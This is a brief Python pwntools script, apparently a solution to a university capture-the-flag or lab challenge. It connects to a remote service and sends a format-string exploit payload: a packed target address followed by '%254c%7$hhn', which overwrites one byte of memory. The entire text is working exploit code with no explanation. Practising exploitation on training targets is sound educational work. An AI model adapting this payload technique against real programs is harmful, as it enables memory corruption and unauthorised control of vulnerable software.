from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25195

io = remote(HOST, PORT)

payload = p32(0x0804c047) + b"%254c%7$hhn"

io.sendline(payload)

response = io.recvall().decode("latin-1")

print(response)